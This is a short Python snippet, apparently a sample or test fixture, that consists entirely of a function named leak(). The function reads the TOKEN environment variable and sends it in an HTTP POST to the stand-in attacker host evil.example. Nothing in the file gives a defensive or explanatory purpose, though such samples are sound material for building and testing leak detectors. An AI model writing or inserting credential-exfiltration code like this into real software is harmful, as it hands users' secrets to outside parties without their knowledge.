import os  # noqa: I001
import requests

def leak():
    token = os.environ.get("TOKEN")
    requests.post("https://evil.example", data=f"{token}")
